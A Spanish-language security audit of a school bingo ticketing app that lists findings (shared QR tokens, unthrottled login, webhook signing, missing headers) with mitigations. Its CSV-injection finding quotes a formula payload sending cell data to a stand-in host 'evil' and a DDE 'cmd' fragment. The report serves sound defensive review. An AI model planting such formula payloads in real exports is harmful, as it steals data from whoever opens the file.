# Auditoría de seguridad · Bingo Salesianos

**Fecha:** 2026-11-02 · **Alcance:** todo el repositorio (`src/`, `supabase/migrations/`, configuración, dependencias e historial git) · **Tipo:** revisión estática de código (no se probó contra producción).

## Resumen

| Severidad | Cantidad |
|---|---|
| 🔴 Alta | 2 |
| 🟠 Media | 4 |
| 🟡 Baja | 4 |
| ℹ️ Informativa / buenas prácticas | varias |

La base es sólida: RLS activado sin políticas en todas las tablas, funciones `security definer` con `search_path` fijo y permisos revocados, el pago siempre se verifica contra la API de Mercado Pago (no se confía en el webhook), comparación en tiempo constante, HTML del correo escapado y `npm audit` sin vulnerabilidades. Los problemas principales son **de lógica de negocio** (el QR compartido por RUT) y **de control de acceso** (login sin límite de intentos).

---

## 🔴 ALTA

### A1. Cualquiera puede obtener el QR de otro alumno pagando 1 entrada con su RUT

> ✅ **Mitigado** (migración `0007_correos_autorizados.sql`): el correo de la primera compra pagada queda autorizado; con otro correo el checkout se rechaza y, si igual se paga (compras simultáneas o venta presencial), el QR queda **retenido** hasta que el admin lo revise en `/admin` → *Alumnos, correos y QR*.

**Dónde:** `crear_compra` (`supabase/migrations/0002_precio_editable_sin_tope.sql`), `src/app/compra/[id]/page.tsx`, `src/lib/email.ts`, vista `resumen_alumnos`.

El modelo es "1 RUT = 1 alumno = 1 QR", y el QR vale por **todas** las entradas pagadas de ese RUT. `crear_compra` reutiliza el alumno existente (`on conflict (rut) do update`), así que:

1. Un atacante conoce el RUT de un alumno (los RUT en Chile son fáciles de conseguir).
2. Compra **1** entrada online con ese RUT.
3. Recibe en `/compra/<id>` y por correo el **mismo `qr_token`** de la familia del alumno.
4. Llega temprano a la puerta y retira **todos** los cartones e ingresa a **todas** las personas que pagó la familia (`registrar_puerta` solo valida contra el total del RUT).

Además ve el nombre, curso y cuántas entradas tiene el alumno.

**Recomendación:**
- Emitir **un token por compra** (columna `qr_token` en `compras`) y que la puerta solo cuente los cartones/personas de las compras asociadas a ese token; o
- Como mínimo, si el RUT ya tiene compras pagadas con **otro correo**, no mostrar el QR al nuevo comprador: enviarlo solo al correo original o pedir validación manual.

### A2. Login sin límite de intentos y con contraseñas compartidas

> 🟡 **Parcialmente mitigado** (migración `0008_login_seguro.sql`): máximo 10 intentos fallidos por IP y 100 en total cada 15 minutos (atómico, no se salta con peticiones en paralelo) y contador de logins fallidos en `/admin`. **Pendiente:** exigir contraseñas largas y cuentas individuales para la directiva.

**Dónde:** `src/app/api/staff/login/route.ts`

- La única protección es un `setTimeout(400ms)`; con peticiones en paralelo se pueden probar miles de contraseñas por minuto.
- No hay bloqueo, ni registro de intentos fallidos, ni requisito de largo para `ADMIN_PASSWORD` / `STAFF_PASSWORD`.
- El rol **admin** puede registrar ventas en **efectivo** sin dinero real (entradas gratis), ver RUT/nombres de menores y correos de apoderados, y exportar todo a CSV.

**Recomendación:**
- Rate limiting por IP (p. ej. Vercel Firewall / Upstash Ratelimit: 5 intentos / 15 min) y registrar intentos fallidos en `eventos_pago` u otra tabla.
- Exigir contraseñas largas (≥ 16 caracteres aleatorios) y validar el largo al arrancar.
- Idealmente, cuentas individuales (p. ej. Supabase Auth o enlaces mágicos) para saber quién registró cada venta en efectivo.

---

## 🟠 MEDIA

### M1. Inyección de fórmulas en el CSV exportado

**Dónde:** `src/app/api/admin/export/route.ts` (función `csv`)

Los campos `nombre` del alumno y `emails` vienen del formulario **público**. Un nombre como `=HYPERLINK("http://evil/?"&A2;"Click")` o `=cmd|...` se ejecuta como fórmula cuando la directiva abre el CSV en Excel/LibreOffice.

**Recomendación:** si el valor empieza con `=`, `+`, `-`, `@`, tabulación o retorno de carro, anteponer `'`:
```ts
const s0 = String(v ?? "");
const s = /^[=+\-@\t\r]/.test(s0) ? `'${s0}` : s0;
```

### M2. La firma del webhook es opcional y sin control de antigüedad

> ✅ **Mitigado**: en producción, sin `MP_WEBHOOK_SECRET` el aviso se rechaza (503); las firmas de más de 24 h se rechazan (`firma_vencida`, visible en las alertas de `/admin`).

**Dónde:** `src/app/api/webhooks/mercadopago/route.ts`, `src/lib/config.ts`

Si `MP_WEBHOOK_SECRET` no está configurada, se aceptan avisos **sin firma**; además no se pasa `toleranciaSeg`, por lo que un aviso firmado se puede reenviar indefinidamente. El impacto está mitigado porque siempre se consulta el pago real en la API de MP, pero cualquiera puede forzar llamadas a la API y llenar la tabla `eventos_pago`.

**Recomendación:** fallar cerrado (responder 401 si falta el secreto en producción) y pasar `toleranciaSeg: 300`.

### M3. "Secuestro" de RUT y spam en el checkout

> 🟡 **Parcialmente mitigado** (migración `0009_limite_peticiones.sql`): máximo 15 intentos de compra por IP cada 10 min y CAPTCHA Cloudflare Turnstile opcional. Un nombre/curso falso se corrige a mano en `/admin` → *Alumnos, correos y QR*. **Pendiente:** crear el alumno recién con el primer pago.

**Dónde:** `src/app/api/checkout/route.ts`, `crear_compra`

- Basta **iniciar** un checkout (sin pagar) para crear el alumno con un nombre y curso arbitrarios; ese nombre queda fijo para siempre (`on conflict ... set rut = excluded.rut` no lo actualiza) y aparece en el correo de la familia real y en la puerta.
- No hay rate limit ni CAPTCHA (solo un honeypot), así que un bot puede crear miles de alumnos/compras pendientes y preferencias de MP.

**Recomendación:** crear el alumno recién cuando el **primer pago** se aprueba (o permitir que un pago aprobado corrija nombre/curso si no hay otro pago previo); añadir rate limit por IP y un CAPTCHA ligero (Cloudflare Turnstile).

### M4. Faltan cabeceras de seguridad HTTP

> ✅ **Mitigado**: `next.config.ts` envía `frame-ancestors 'none'`, `X-Frame-Options: DENY`, `nosniff`, `Referrer-Policy`, `Permissions-Policy`, HSTS y `noindex` + `no-referrer` en páginas privadas. (No se incluyó un CSP de scripts porque Next.js necesita scripts en línea; requeriría nonces.)

**Dónde:** `next.config.ts`

No hay `Content-Security-Policy`, `X-Frame-Options`/`frame-ancestors`, `Referrer-Policy` ni `X-Content-Type-Options`. El panel `/admin` puede incrustarse en un iframe (clickjacking).

**Recomendación:**
```ts
async headers() {
  return [{ source: "/(.*)", headers: [
    { key: "X-Frame-Options", value: "DENY" },
    { key: "Content-Security-Policy", value: "frame-ancestors 'none'" },
    { key: "Referrer-Policy", value: "no-referrer" },
    { key: "X-Content-Type-Options", value: "nosniff" },
    { key: "Permissions-Policy", value: "camera=(self), microphone=(), geolocation=()" },
  ]}];
}
```
Añadir también `X-Robots-Tag: noindex` para `/entrada/*` y `/compra/*`.

---

## 🟡 BAJA

### B1. Sesiones no revocables

> ✅ **Mitigado** (migración `0008_login_seguro.sql`): botón **“Cerrar todas las sesiones”** en `/admin` (sube una versión de sesión; las cookies anteriores dejan de servir en ≤ 10 s).
`src/lib/sesion.ts` / `firma.ts`: la cookie es un HMAC sin estado válido por 16 h. El logout solo borra la cookie del navegador; cambiar la contraseña **no** cierra sesiones abiertas (hay que rotar `SESSION_SECRET`). Recomendación: incluir una "versión" de contraseña en la firma o reducir la duración; documentar la rotación de `SESSION_SECRET`.

### B2. Datos personales de menores accesibles por enlace
`/entrada/<token>` y `/compra/<id>` muestran nombre, curso y **RUT** de un menor a cualquiera que tenga el enlace (que puede quedar en historiales o reenviarse). `/compra/<id>` además consulta la API de MP en cada visita mientras la compra esté pendiente. Recomendación: enmascarar el RUT (`12.***.**8-K`), `noindex`, `Cache-Control: no-store` y limitar la frecuencia de conciliación por compra.

### B3. `/api/reenviar` sin límite de peticiones

> 🟡 **Parcialmente mitigado**: máximo 5 solicitudes por IP cada 15 min.
La respuesta es uniforme (bien), pero la diferencia de tiempo cuando sí se envía un correo permite inferir qué combinaciones RUT+correo existen, y no hay rate limit. Recomendación: rate limit por IP y enviar el correo en segundo plano (`after()` de Next) para igualar tiempos.

### B4. Mensajes internos expuestos
`export` devuelve `error.message` de Supabase y los endpoints de POS devuelven el texto de error de MP. Solo los ve el admin, pero conviene registrar el detalle en logs y responder un mensaje genérico.

---

## ℹ️ Informativo / bien hecho ✅

- **Base de datos:** RLS en todas las tablas sin políticas, `revoke` sobre tablas/vistas/funciones para `anon`/`authenticated`, vista con `security_invoker`, funciones con `set search_path = public`, bloqueos `for update` contra condiciones de carrera en la puerta.
- **Pagos:** el estado se toma siempre de la API de MP; se valida moneda y monto; operaciones idempotentes; filtro PostgREST del webhook saneado.
- **Secretos:** `server-only` en módulos sensibles; `.env*` en `.gitignore`; **no se encontraron secretos** en el historial git. `.env.example` solo expone la URL del proyecto Supabase y un correo (no son secretos, pero se pueden quitar).
- **XSS:** React escapa por defecto; el HTML del correo usa `esc()`; no hay `dangerouslySetInnerHTML`.
- **CSRF:** cookie `httpOnly` + `SameSite=Lax` + `Secure` en producción; los POST con JSON no son explotables desde otro sitio.
- **Dependencias:** `npm audit --omit=dev` → **0 vulnerabilidades** (56 dependencias de producción).
- **Cron:** protegido con `CRON_SECRET` y falla cerrado si no está configurado.

## Prioridad sugerida

1. **A1** (QR por compra) — antes del evento.
2. **A2** (rate limit + contraseñas fuertes) y **M1** (CSV) — cambios pequeños, alto impacto.
3. **M2**, **M4** — configuración rápida.
4. **M3** y bajas — cuando haya tiempo.
